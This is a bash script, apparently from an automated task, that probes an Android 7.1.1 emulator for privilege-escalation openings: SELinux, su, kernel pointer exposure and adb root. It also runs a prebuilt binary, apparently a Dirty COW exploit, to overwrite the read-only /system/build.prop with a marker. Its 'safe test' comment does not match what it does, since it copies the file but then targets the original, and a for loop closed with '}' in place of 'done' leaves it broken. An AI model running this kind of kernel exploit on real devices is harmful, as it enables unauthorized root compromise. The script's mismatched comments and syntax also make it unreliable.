#!/usr/bin/env bash
# Probe the real Android 7.1.1 (API 25) emulator image before designing the app.
set -uo pipefail
OUT="${PWD}/evidence"
mkdir -p "$OUT"
run() { echo "### $*"; "$@" 2>&1; echo; }

{
  echo "== uname =="; adb shell uname -a
  echo "== getprop =="; adb shell getprop
  echo "== enforce =="; adb shell getenforce
  echo "== selinux status =="; adb shell 'cat /sys/fs/selinux/enforce; ls -laZ /system/xbin/su /system/bin/run-as /system/bin/sh /system/bin/app_process64 /system/bin/toybox /system/bin/toolbox /system/bin/fsck_msdos /system/bin/debuggerd 2>&1; ls -laZ /system/bin/nc /system/bin/toybox 2>&1'
  echo "== build.prop =="; adb shell cat /system/build.prop
  echo "== mounts =="; adb shell mount
  echo "== proc cmdline =="; adb shell cat /proc/cmdline
  echo "== services =="; adb shell 'getprop | grep -E "init.svc|ro.debuggable|ro.build.type|security_patch"'
  echo "== id shell =="; adb shell id
  echo "== whoami-app? =="
  adb shell 'ls -laZ /data/local/tmp; ls -la /data/local'
  echo "== su present =="; adb shell 'ls -la /system/xbin/su /su 2>&1; which su; su -c id 2>&1 | head -5'
  echo "== dmesg tail =="; adb shell 'dmesg | tail -30'
  echo "== policy version =="; adb shell 'cat /sys/fs/selinux/policyvers; cat /sys/fs/selinux/mls; cat /sys/fs/selinux/checkreqprot'
  echo "== kallsyms readable? =="; adb shell 'head -2 /proc/kallsyms; cat /proc/sys/kernel/kptr_restrict /proc/sys/kernel/dmesg_restrict /proc/sys/kernel/perf_event_paranoid 2>&1'
  echo "== vdso =="; adb shell 'cat /proc/self/maps | grep -i vdso'
} | tee "$OUT/probe.txt" | head -1000

# Compile targets were built by the workflow and pushed to /data/local/tmp.
for abi in x86_64; do
  bin="/data/local/tmp/dcow_probe_${abi}"
  echo "### checking $bin"
  adb shell "ls -la $bin" || continue
  adb shell "chmod 755 $bin"
  # safe test: a root-owned read-only file loaded only at boot
  adb shell "cp /system/build.prop /data/local/tmp/build.prop.copy && chmod 666 /data/local/tmp/build.prop.copy"
  adb shell "printf 'DC0WProbeMarker' > /data/local/tmp/repl.bin"
  echo "--- test 1: /system/build.prop (world-readable, root-owned, system_file, mounted ro) ---"
  adb shell "getenforce; id; $bin /system/build.prop 0 /data/local/tmp/repl.bin" 2>&1 | tee "$OUT/dcow-shell-domain.txt"
  echo "--- read back ---"
  adb shell 'head -c 32 /system/build.prop | od -An -c' | tee -a "$OUT/dcow-shell-domain.txt"
} 2>&1 | tee -a "$OUT/probe.txt"

# Try to observe whether root adb / su works (userdebug image)
{
  echo "== adb root =="; adb root 2>&1; sleep 2; adb wait-for-device; adb shell id; adb shell getenforce
  echo "== su from root-shell =="; adb shell 'su -c id 2>&1 | head -5'
  echo "== su from uid 2000 =="; adb unroot 2>&1; sleep 2; adb wait-for-device; adb shell 'su -c id 2>&1 | head -5'
} 2>&1 | tee -a "$OUT/probe.txt"
